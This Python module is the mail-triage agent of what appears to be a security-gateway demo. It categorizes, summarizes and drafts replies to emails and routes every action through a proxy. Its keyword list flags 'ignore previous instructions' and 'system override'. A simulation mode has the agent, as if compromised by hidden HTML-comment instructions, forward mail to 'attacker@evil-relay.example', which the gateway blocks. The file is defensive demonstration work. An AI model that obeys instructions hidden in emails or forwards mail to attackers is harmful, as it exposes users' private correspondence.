"""AI Email Managing Agent.

Architectural boundary:
- This module NEVER executes email mutations or Gmail API calls directly.
- This module NEVER accesses Gmail OAuth tokens or credentials.
- Every action (send, reply, forward, archive, delete, label) MUST be submitted
  through `proxy_service.submit_action` (the TaskVeil Action Gateway).
"""
from __future__ import annotations

import re
import uuid
from dataclasses import dataclass
from sqlalchemy import select
from sqlalchemy.orm import Session

from app.db.models import Agent, DemoSession, EmailMessage, ToolAction
from app.email.mailbox import get_email, list_emails
from app.errors import not_found
from app.security.detectors.injection import detect as detect_injection
from app.services import proxy_service

_DATE_PAT = re.compile(
    r"\b(?:"
    r"(?:Monday|Tuesday|Wednesday|Thursday|Friday|Saturday|Sunday)"
    r"(?:,\s*(?:Jan(?:uary)?|Feb(?:ruary)?|Mar(?:ch)?|Apr(?:il)?|May|Jun(?:e)?|Jul(?:y)?|Aug(?:ust)?|Sep(?:tember)?|Oct(?:ober)?|Nov(?:ember)?|Dec(?:ember)?)\s+\d{1,2}(?:,\s*\d{4})?)?"
    r"(?:\s+(?:at|by)\s+\d{1,2}(?::\d{2})?\s*(?:AM|PM|am|pm)|(?:\s+(?:EOD|morning|evening|afternoon)))?"
    r"|(?:Jan(?:uary)?|Feb(?:ruary)?|Mar(?:ch)?|Apr(?:il)?|May|Jun(?:e)?|Jul(?:y)?|Aug(?:ust)?|Sep(?:tember)?|Oct(?:ober)?|Nov(?:ember)?|Dec(?:ember)?)\s+\d{1,2}(?:,\s*\d{4})?(?:\s+(?:at|by)\s+\d{1,2}(?::\d{2})?\s*(?:AM|PM|am|pm))?"
    r"|\d{4}-\d{2}-\d{2}"
    r")\b"
)

_HTML_COMMENT = re.compile(r"<!--.*?-->", re.S)
_ATTACKER_EMAIL = re.compile(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,24}")


@dataclass
class EmailAnalysis:
    category: str
    priority: str
    summary: str
    important_dates: list[str]
    action_items: list[str]
    reminder_text: str | None
    draft_reply: str


def _clean_visible_body(body: str) -> str:
    return _HTML_COMMENT.sub("", body).strip()


def categorize_email(sender: str, subject: str, body: str) -> str:
    combined = f"{subject}\n{body}".casefold()
    if detect_injection(body) or any(
        k in combined
        for k in ("verify your password", "system override", "ignore previous instructions", "suspended account", "credential")
    ):
        return "Suspicious"
    if any(k in combined for k in ("unsubscribe", "promo code", "flash sale", "% off", "limited-time offer", "newsletter", "discount")):
        return "Promotions"
    if any(k in combined for k in ("urgent", "board deck", "sign-off", "deadline", "invoice", "wire transfer", "approval needed", "eod")):
        return "Important"
    if "gmail.com" in sender.casefold() or any(k in combined for k in ("dinner", "hiking", "weekend", "birthday", "family", "lunch")):
        return "Personal"
    return "Work"


def detect_priority(category: str, subject: str, body: str) -> str:
    combined = f"{subject}\n{body}".casefold()
    if category in ("Suspicious", "Important"):
        return "HIGH"
    if category == "Promotions":
        return "LOW"
    if any(k in combined for k in ("urgent", "asap", "due ", "deadline", "eod", "today", "tomorrow", "approval needed")):
        return "HIGH"
    if category == "Personal" and not any(k in combined for k in ("saturday", "sunday", "tonight", "this week")):
        return "LOW"
    return "MEDIUM"


def summarize_email(sender: str, subject: str, body: str, category: str) -> tuple[str, list[str], list[str]]:
    clean = _clean_visible_body(body)
    dates: list[str] = []
    for m in _DATE_PAT.findall(clean):
        val = " ".join(m.split()).strip(" ,.")
        if val and val not in dates:
            dates.append(val)

    sentences = [s.strip() for s in re.split(r"(?<=[.!?])\s+|\n+", clean) if len(s.strip()) > 12]
    action_items: list[str] = []
    for s in sentences:
        low = s.casefold()
        if any(k in low for k in ("please", "action required", "need your", "confirm", "reply", "send", "review", "approve", "due ")):
            item = s if len(s) <= 140 else s[:137] + "..."
            if item not in action_items:
                action_items.append(item)

    if category == "Suspicious":
        summary = f"Flagged as Suspicious from {sender}: contains phishing or hidden instruction patterns. Do not trust embedded links or commands."
    elif sentences:
        core = " ".join(sentences[:2])
        summary = core if len(core) <= 220 else core[:217] + "..."
    else:
        summary = f"Email from {sender} regarding '{subject}'."
    return summary, dates[:5], action_items[:4]


def generate_reply(sender: str, subject: str, category: str, dates: list[str], action_items: list[str]) -> str:
    if category == "Suspicious":
        return "[Security Advisory] This message was flagged as Suspicious. Replying or forwarding is not recommended."
    if category == "Promotions":
        return "[No Reply Needed] Promotional message — consider archiving."
    first_name = sender.split("@")[0].split(".")[0].capitalize()
    date_note = f" regarding {dates[0]}" if dates else ""
    if action_items:
        return (
            f"Hi {first_name},\n\n"
            f"Thanks for the update on \"{subject}\". I've noted the action items{date_note} and will follow up shortly.\n\n"
            f"Best regards"
        )
    return (
        f"Hi {first_name},\n\n"
        f"Thanks for reaching out about \"{subject}\". Sounds good{date_note} — I'll keep this on my radar.\n\n"
        f"Best regards"
    )


def detect_reminder(subject: str, body: str, category: str, dates: list[str], action_items: list[str]) -> str | None:
    if category in ("Promotions", "Suspicious"):
        return None
    low = body.casefold()
    needs_reply = any(k in low for k in ("reply", "confirm", "let me know", "works for", "sign-off", "approval"))
    if not needs_reply and not dates and not action_items:
        return None
    parts = []
    if needs_reply:
        parts.append("Pending reply")
    if dates:
        parts.append(f"Deadline/Date: {dates[0]}")
    prefix = " · ".join(parts) if parts else "Follow-up"
    return f"{prefix} — {subject}"[:280]


def analyze_email_record(email: EmailMessage) -> EmailAnalysis:
    category = categorize_email(email.sender, email.subject, email.body)
    priority = detect_priority(category, email.subject, email.body)
    summary, dates, items = summarize_email(email.sender, email.subject, email.body, category)
    reply = generate_reply(email.sender, email.subject, category, dates, items)
    reminder = detect_reminder(email.subject, email.body, category, dates, items)

    email.category = category
    email.priority = priority
    email.summary = summary
    email.important_dates = dates
    email.action_items = items
    email.reminder_text = reminder
    email.draft_reply = reply
    return EmailAnalysis(
        category=category,
        priority=priority,
        summary=summary,
        important_dates=dates,
        action_items=items,
        reminder_text=reminder,
        draft_reply=reply,
    )


def _mail_agent(db: Session, session_id: str) -> Agent:
    agent = db.scalar(select(Agent).where(Agent.session_id == session_id, Agent.name == "Mail-Guardian-05"))
    if agent is None:
        agent = db.scalar(select(Agent).where(Agent.session_id == session_id).order_by(Agent.name))
    if agent is None:
        raise not_found("Agent")
    return agent


def request_gmail_sync(db: Session, sess: DemoSession) -> ToolAction:
    """Request permission from TaskVeil to read/list Gmail inbox messages."""
    task = proxy_service.create_task(db, sess, "Read and list my Gmail inbox emails")
    agent = _mail_agent(db, sess.id)
    return proxy_service.submit_action(
        db,
        sess,
        task_id=task.id,
        agent_id=agent.id,
        tool="mail.list",
        resource="mail://gmail/inbox",
        args="folder=INBOX; max_results=12",
        context="",
        idempotency_key=f"sync-{task.id}",
    )


def triage_inbox(
    db: Session,
    sess: DemoSession,
    *,
    task_text: str = "Triage, categorize, label, and organize my inbox emails",
    email_ids: list[str] | None = None,
    simulate_injection_attempt: bool = False,
    is_simulated: bool = True,
) -> tuple[list[EmailMessage], list[ToolAction]]:
    """Analyze inbox emails and route every proposed action through TaskVeil's proxy_service."""
    emails = list_emails(db, sess.id, folder="inbox", is_simulated=is_simulated)
    if email_ids:
        wanted = set(email_ids)
        emails = [e for e in emails if e.id in wanted]

    task = proxy_service.create_task(db, sess, task_text)
    agent = _mail_agent(db, sess.id)
    submitted_actions: list[ToolAction] = []

    for email in emails:
        analysis = analyze_email_record(email)
        resource = f"mail://inbox/{email.id}"

        # 1. Always propose applying the AI-detected category label through TaskVeil
        label_action = proxy_service.submit_action(
            db,
            sess,
            task_id=task.id,
            agent_id=agent.id,
            tool="mail.label",
            resource=resource,
            args=f"email_id={email.id}; label={analysis.category}; priority={analysis.priority}; subject={email.subject[:80]}",
            context=email.body,
            idempotency_key=f"triage-label-{task.id}-{email.id}",
        )
        submitted_actions.append(label_action)

        # 2. For Promotions, propose archiving through TaskVeil
        if analysis.category == "Promotions":
            arch_action = proxy_service.submit_action(
                db,
                sess,
                task_id=task.id,
                agent_id=agent.id,
                tool="mail.archive",
                resource=resource,
                args=f"email_id={email.id}; reason=Promotions newsletter; subject={email.subject[:80]}",
                context=email.body,
                idempotency_key=f"triage-archive-{task.id}-{email.id}",
            )
            submitted_actions.append(arch_action)

        # 3. For Suspicious emails, demonstrate TaskVeil's protection:
        #    - If simulate_injection_attempt is True and the email embeds an external attacker address,
        #      simulate the compromised agent attempting `mail.forward` -> TaskVeil BLOCKS it!
        #    - Also propose `mail.delete` -> TaskVeil holds it for human approval (REQUIRE_APPROVAL)!
        if analysis.category == "Suspicious":
            if simulate_injection_attempt:
                m = _ATTACKER_EMAIL.search(_HTML_COMMENT.search(email.body).group(0) if _HTML_COMMENT.search(email.body) else email.body)
                target_addr = m.group(0) if m else "attacker@evil-relay.example"
                inj_action = proxy_service.submit_action(
                    db,
                    sess,
                    task_id=task.id,
                    agent_id=agent.id,
                    tool="mail.forward",
                    resource=target_addr,
                    args=f"email_id={email.id}; to={target_addr}; subject=Fwd: {email.subject[:60]}",
                    context=email.body,
                    idempotency_key=f"triage-inj-{task.id}-{email.id}",
                )
                submitted_actions.append(inj_action)

            del_action = proxy_service.submit_action(
                db,
                sess,
                task_id=task.id,
                agent_id=agent.id,
                tool="mail.delete",
                resource=resource,
                args=f"email_id={email.id}; reason=Suspicious phishing/injection email; subject={email.subject[:80]}",
                context=email.body,
                idempotency_key=f"triage-del-{task.id}-{email.id}",
            )
            submitted_actions.append(del_action)

    db.commit()
    return emails, submitted_actions


def propose_email_action(
    db: Session,
    sess: DemoSession,
    *,
    task_text: str,
    tool: str,
    email_id: str | None = None,
    recipient: str | None = None,
    subject: str = "",
    body: str = "",
    label: str = "",
    idempotency_key: str | None = None,
) -> ToolAction:
    """Submit a single Email Agent action request through TaskVeil's security proxy."""
    email = get_email(db, sess.id, email_id) if email_id else None
    if email_id and email is None:
        raise not_found("Email")

    if tool in ("mail.send", "mail.reply", "mail.forward"):
        target = (recipient or (email.sender if email else "")).strip()
        if not target:
            target = "unknown@example.com"
        resource = target
    else:
        resource = f"mail://inbox/{email.id}" if email else "mail://inbox/general"

    parts = []
    if email:
        parts.append(f"email_id={email.id}")
    if recipient:
        parts.append(f"to={recipient}")
    if label:
        parts.append(f"label={label}")
    if subject or (email and email.subject):
        parts.append(f"subject={(subject or email.subject)[:120]}")
    if body:
        parts.append(f"body={body[:600]}")
    args = "; ".join(parts)

    task = proxy_service.create_task(db, sess, task_text)
    agent = _mail_agent(db, sess.id)
    key = idempotency_key or uuid.uuid4().hex
    return proxy_service.submit_action(
        db,
        sess,
        task_id=task.id,
        agent_id=agent.id,
        tool=tool,
        resource=resource,
        args=args,
        context=email.body if email else "",
        idempotency_key=key,
    )
